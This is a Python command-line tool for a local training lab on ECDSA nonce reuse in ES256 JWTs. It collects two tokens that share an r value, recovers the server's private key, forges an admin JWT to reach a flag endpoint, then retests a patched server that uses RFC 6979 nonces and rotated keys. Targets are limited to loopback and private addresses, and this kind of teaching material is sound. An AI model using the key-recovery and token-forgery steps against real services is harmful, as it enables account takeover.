"""Rich CLI for the local JWT ES256 nonce-reuse lab."""

from __future__ import annotations

import argparse
import base64
import hashlib
import ipaddress
import json
import os
import secrets
import socket
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import urlparse

import requests
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
from rich.console import Console
from rich.panel import Panel
from rich.table import Table

CLI_DIR = Path(__file__).resolve().parent
DEMO_DIR = CLI_DIR.parent
PROJECT_ROOT = DEMO_DIR.parents[1]
ARTIFACTS = CLI_DIR / "artifacts"
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from signatures.base_signer import get_curve  # noqa: E402
from signatures.nonce_reuse_attacker import recover_private_key  # noqa: E402

if os.name == "nt":
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(encoding="utf-8", errors="replace")
console = Console(legacy_windows=False)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_decode(data: str) -> bytes:
    return base64.urlsafe_b64decode(data + "=" * (-len(data) % 4))


def require_lab_url(url: str) -> str:
    """Allow HTTP targets only when every resolved address is private/loopback."""
    parsed = urlparse(url)
    if parsed.scheme != "http" or not parsed.hostname or parsed.username or parsed.password:
        raise ValueError("URL phải là HTTP tới IP/host của lab, không chứa thông tin đăng nhập.")
    try:
        addresses = {ipaddress.ip_address(parsed.hostname)}
    except ValueError:
        try:
            addresses = {
                ipaddress.ip_address(item[4][0].split("%", 1)[0])
                for item in socket.getaddrinfo(parsed.hostname, parsed.port or 80, type=socket.SOCK_STREAM)
            }
        except OSError as exc:
            raise ValueError(f"Không phân giải được host lab {parsed.hostname!r}: {exc}") from exc
    if not addresses or any(not (addr.is_loopback or addr.is_private) or addr.is_unspecified for addr in addresses):
        raise ValueError("Chỉ cho phép loopback hoặc IP riêng; không dùng host Internet công cộng.")
    return url.rstrip("/")


def require_lab_bind(host: str, allow_lan: bool) -> None:
    if host in {"0.0.0.0", "::"}:
        if not allow_lan:
            raise ValueError("Bind toàn interface cần thêm --allow-lan; chỉ dùng trong LAN lab cô lập.")
        return
    try:
        addr = ipaddress.ip_address(host)
    except ValueError as exc:
        raise ValueError("Host bind phải là IP loopback, IP riêng, hoặc 0.0.0.0 với --allow-lan.") from exc
    if not (addr.is_loopback or addr.is_private) or addr.is_unspecified:
        raise ValueError("Chỉ cho phép bind loopback hoặc IP riêng của máy lab.")
    if not addr.is_loopback and not allow_lan:
        raise ValueError("Bind IP LAN cần thêm --allow-lan.")


def get_json(url: str) -> dict:
    response = requests.get(url, timeout=5)
    response.raise_for_status()
    return response.json()


def write_json(path: Path, value: dict) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(value, ensure_ascii=False, indent=2), encoding="utf-8")


def parse_jwt(token: str) -> dict:
    header_b64, payload_b64, sig_b64 = token.split(".")
    header = json.loads(b64url_decode(header_b64))
    payload = json.loads(b64url_decode(payload_b64))
    raw_sig = b64url_decode(sig_b64)
    if len(raw_sig) != 64:
        raise ValueError("Token không có chữ ký ES256 R||S dài 64 byte.")
    return {
        "header": header,
        "payload": payload,
        "r": str(int.from_bytes(raw_sig[:32], "big")),
        "s": str(int.from_bytes(raw_sig[32:], "big")),
        "signing_input": f"{header_b64}.{payload_b64}",
        "token": token,
    }


def recovery_records(parsed_tokens: list[dict]) -> list[dict]:
    return [
        {
            "r": item["r"],
            "s": item["s"],
            "msg_hash": hashlib.sha256(item["signing_input"].encode("ascii")).hexdigest(),
        }
        for item in parsed_tokens
    ]


def make_admin_jwt(private_d: int, kid: str) -> str:
    private_key = ec.derive_private_key(private_d, ec.SECP256R1())
    now = int(time.time())
    header = {"alg": "ES256", "typ": "JWT", "kid": kid}
    payload = {
        "sub": "admin",
        "role": "admin",
        "iat": now,
        "exp": now + 300,
        "jti": f"lab-cli-{secrets.token_hex(6)}",
    }
    h64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{h64}.{p64}".encode("ascii")
    der_signature = private_key.sign(signing_input, ec.ECDSA(hashes.SHA256()))
    r, s = decode_dss_signature(der_signature)
    raw_signature = r.to_bytes(32, "big") + s.to_bytes(32, "big")
    return f"{h64}.{p64}.{b64url_encode(raw_signature)}"


def step(title: str, body: str, style: str = "cyan") -> None:
    console.print(Panel(body, title=title, border_style=style, expand=False))


def start_server(args: argparse.Namespace) -> int:
    require_lab_bind(args.host, args.allow_lan)
    port = args.port or (8001 if args.edition == "vulnerable" else 8002)
    script = DEMO_DIR / ("app.py" if args.edition == "vulnerable" else "patched_app.py")
    step(
        f"Khởi chạy server {args.edition}",
        f"Bind: {args.host}:{port}\nScript: {script.name}\nCtrl+C để dừng server.",
        "yellow" if args.edition == "vulnerable" else "green",
    )
    return subprocess.call([sys.executable, str(script), "--host", args.host, "--port", str(port)], cwd=DEMO_DIR)


def do_attack(args: argparse.Namespace) -> int:
    base_url = require_lab_url(args.url)
    health = get_json(f"{base_url}/health")
    if health.get("nonce_mode") != "FIXED_REUSED_NONCE_VULNERABLE":
        raise ValueError(f"Đích không phải server dễ tổn thương của lab: {health}")
    jwks = get_json(f"{base_url}/jwks")
    key = jwks["keys"][0]
    params = jwks["curve_params"]
    if key.get("crv") != "P-256" or key.get("alg") != "ES256":
        raise ValueError("Server lab không công bố khóa ES256/P-256 như mong đợi.")

    step("Bước 1/4 · Thu thập hai JWT", f"Server: {base_url}\nNonce mode: {health['nonce_mode']}")
    collected = []
    for username in ("cli-alice", "cli-bob"):
        response = requests.post(f"{base_url}/auth/login", json={"username": username}, timeout=5)
        response.raise_for_status()
        collected.append({"username": username, **parse_jwt(response.json()["access_token"])})

    if collected[0]["r"] != collected[1]["r"]:
        raise RuntimeError("Không thấy r trùng; cần server lab chạy nonce cố định và đúng corpus.")
    pubkey = {
        "kid": key["kid"], "curve": key["crv"],
        **{name: str(params[name]) for name in ("qx", "qy", "p", "a", "b", "gx", "gy", "order_n")},
    }
    corpus = {"server_base_url": base_url, "pubkey": pubkey, "tokens": collected}
    write_json(ARTIFACTS / "collected_tokens.json", corpus)

    repeated_r = collected[0]["r"]
    short_r = f"{repeated_r[:16]}…{repeated_r[-12:]}"
    step("Bước 2/4 · Khôi phục khóa từ r trùng", f"r trùng: {short_r}\nHai signing input khác nhau: {collected[0]['signing_input'] != collected[1]['signing_input']}")
    curve = get_curve("P-256")
    public_key = (int(params["qx"]), int(params["qy"]))
    recovered = recover_private_key(curve, recovery_records(collected), public_key=public_key)
    if not recovered.success or recovered.d is None or not recovered.verified_by_public_key:
        raise RuntimeError(f"Không xác minh được khóa khôi phục: {recovered.reason}")

    step("Bước 3/4 · Ký JWT admin", "Đã xác minh d·G = Q. Tạo JWT ES256 có role=admin; không lưu d vào đĩa.")
    forged = make_admin_jwt(recovered.d, key["kid"])
    ARTIFACTS.mkdir(parents=True, exist_ok=True)
    (ARTIFACTS / "legacy_admin.jwt").write_text(forged, encoding="ascii")
    response = requests.get(
        f"{base_url}/admin/flag", headers={"Authorization": f"Bearer {forged}"}, timeout=5,
    )
    body = response.json()
    table = Table(title="Kết quả truy cập hệ thống lab")
    table.add_column("HTTP")
    table.add_column("Trạng thái")
    table.add_column("Flag lab")
    table.add_row(str(response.status_code), str(body.get("status", body.get("error"))), str(body.get("flag", "—")))
    console.print(table)
    if response.status_code != 200 or body.get("status") != "ADMIN_ACCESS_GRANTED":
        raise RuntimeError(f"Server không chấp nhận JWT lab: {body}")
    write_json(ARTIFACTS / "attack_evidence.json", {
        "target": base_url,
        "kid": key["kid"],
        "same_r": True,
        "key_verified_against_jwks": recovered.verified_by_public_key,
        "admin_http_status": response.status_code,
        "admin_status": body.get("status"),
        "flag": body.get("flag"),
        "legacy_token_file": "legacy_admin.jwt",
    })
    step("Hoàn tất", f"Token cũ lưu cục bộ: {ARTIFACTS / 'legacy_admin.jwt'}\nEvidence: {ARTIFACTS / 'attack_evidence.json'}", "green")
    return 0


def do_retest(args: argparse.Namespace) -> int:
    base_url = require_lab_url(args.url)
    old_token_path = Path(args.old_token).expanduser().resolve()
    if not old_token_path.is_file():
        raise FileNotFoundError(f"Không tìm thấy JWT admin cũ: {old_token_path}; chạy lệnh attack trước.")
    old_token = old_token_path.read_text(encoding="ascii").strip()
    old_header = json.loads(b64url_decode(old_token.split(".")[0]))
    old_kid = old_header.get("kid")
    if not old_kid:
        raise ValueError("JWT cũ không có kid.")

    health = get_json(f"{base_url}/health")
    if health.get("nonce_mode") != "RFC6979_DETERMINISTIC_HMAC_SHA256":
        raise ValueError(f"Đích không phải server đã vá: {health}")
    jwks = get_json(f"{base_url}/jwks")
    active_kid = health["active_kid"]
    valid_kids = {item["kid"] for item in jwks["keys"]}
    if old_kid in valid_kids:
        raise RuntimeError("kid cũ vẫn còn trong JWKS; server chưa hoàn tất rotation/revocation.")

    step("Bước 1/3 · Phát hành chữ ký trên signer RFC 6979", f"Server vá: {base_url}\nActive kid: {active_kid}\nOld kid bị loại: {old_kid not in valid_kids}")
    parsed_new = []
    for username in ("retest-alice", "retest-bob"):
        response = requests.post(f"{base_url}/auth/login", json={"username": username}, timeout=5)
        response.raise_for_status()
        item = parse_jwt(response.json()["access_token"])
        if item["header"].get("kid") != active_kid:
            raise RuntimeError("JWT mới không dùng khóa active sau vá.")
        item["msg_hash"] = hashlib.sha256(item["signing_input"].encode("ascii")).hexdigest()
        parsed_new.append(item)

    repeated_r = parsed_new[0]["r"] == parsed_new[1]["r"]
    if repeated_r:
        raise RuntimeError("Phát hiện r lặp trên hai thông điệp khác nhau của signer vá.")
    curve_params = jwks["curve_params"]
    public_key = (int(curve_params["qx"]), int(curve_params["qy"]))
    recovery = recover_private_key(get_curve("P-256"), recovery_records(parsed_new), public_key=public_key)
    if recovery.success:
        raise RuntimeError("Bất ngờ: bộ khôi phục tìm được khóa từ hai chữ ký mới.")
    console.print("[green]r mới không trùng; không khôi phục được khóa từ cặp chữ ký.[/green]")

    step("Bước 2/3 · Thử JWT admin khóa cũ", "Gửi lại token admin đã ký bằng khóa trước vá; kỳ vọng HTTP 401 do kid không còn được tin cậy.")
    old_response = requests.get(
        f"{base_url}/admin/flag", headers={"Authorization": f"Bearer {old_token}"}, timeout=5,
    )
    old_body = old_response.json()
    if old_response.status_code != 401:
        raise RuntimeError(f"JWT admin cũ không bị từ chối như mong đợi: HTTP {old_response.status_code} {old_body}")

    step("Bước 3/3 · Kiểm soát quyền user", "JWT mới có chữ ký hợp lệ nhưng role=user; kỳ vọng HTTP 403 tại endpoint admin.")
    user_response = requests.get(
        f"{base_url}/admin/flag", headers={"Authorization": f"Bearer {parsed_new[0]['token']}"}, timeout=5,
    )
    user_body = user_response.json()
    if user_response.status_code != 403:
        raise RuntimeError(f"JWT user không bị chặn đúng quyền: HTTP {user_response.status_code} {user_body}")

    table = Table(title="Kết quả retest sau vá")
    table.add_column("Kiểm tra")
    table.add_column("Kết quả")
    table.add_column("HTTP")
    table.add_row("r lặp trên hai JWT mới", "Không", "—")
    table.add_row("Khôi phục khóa từ chữ ký mới", "Thất bại như dự kiến", "—")
    table.add_row("JWT admin ký bằng khóa cũ", "Bị từ chối", str(old_response.status_code))
    table.add_row("JWT user vào endpoint admin", "Bị chặn theo quyền", str(user_response.status_code))
    console.print(table)
    write_json(ARTIFACTS / "retest_evidence.json", {
        "target": base_url,
        "nonce_mode": health["nonce_mode"],
        "active_kid": active_kid,
        "old_kid_absent_from_jwks": old_kid not in valid_kids,
        "new_r_values_distinct": not repeated_r,
        "new_key_recovery_success": recovery.success,
        "old_forged_admin_http_status": old_response.status_code,
        "old_forged_admin_error": old_body.get("error"),
        "new_user_admin_http_status": user_response.status_code,
    })
    step("C7 đạt", f"JWT cũ bị từ chối (401); JWT user bị chặn (403). Evidence lưu tại {ARTIFACTS / 'retest_evidence.json'}", "green")
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Demo JWT ES256 lab — Rich CLI")
    sub = parser.add_subparsers(dest="command", required=True)

    serve = sub.add_parser("serve", help="Chạy app lab vulnerable hoặc patched")
    serve.add_argument("edition", choices=("vulnerable", "patched"))
    serve.add_argument("--host", default="127.0.0.1", help="Loopback/IP riêng; 0.0.0.0 cần --allow-lan")
    serve.add_argument("--port", type=int, help="Mặc định: 8001 vulnerable, 8002 patched")
    serve.add_argument("--allow-lan", action="store_true", help="Cho phép bind vào interface LAN trong lab riêng")
    serve.set_defaults(func=start_server)

    attack = sub.add_parser("attack", help="Thu thập 2 token lab, khôi phục d và xác nhận truy cập admin")
    attack.add_argument("--url", default="http://127.0.0.1:8001", help="URL loopback hoặc IP riêng của server vulnerable")
    attack.set_defaults(func=do_attack)

    retest = sub.add_parser("retest", help="Kiểm tra nonce mới, thất bại phục hồi và từ chối JWT khóa cũ")
    retest.add_argument("--url", default="http://127.0.0.1:8002", help="URL loopback hoặc IP riêng của server patched")
    retest.add_argument("--old-token", default=str(ARTIFACTS / "legacy_admin.jwt"), help="JWT admin được tạo bởi attack")
    retest.set_defaults(func=do_retest)
    return parser


def main() -> int:
    args = build_parser().parse_args()
    console.print(Panel.fit("[bold cyan]JWT ES256 · LAB CLI[/bold cyan]\nNonce reuse → recovery → admin access → patched retest"))
    try:
        return args.func(args)
    except (requests.RequestException, ValueError, FileNotFoundError, RuntimeError, KeyError) as exc:
        console.print(Panel(str(exc), title="Demo dừng", border_style="red"))
        return 2


if __name__ == "__main__":
    raise SystemExit(main())
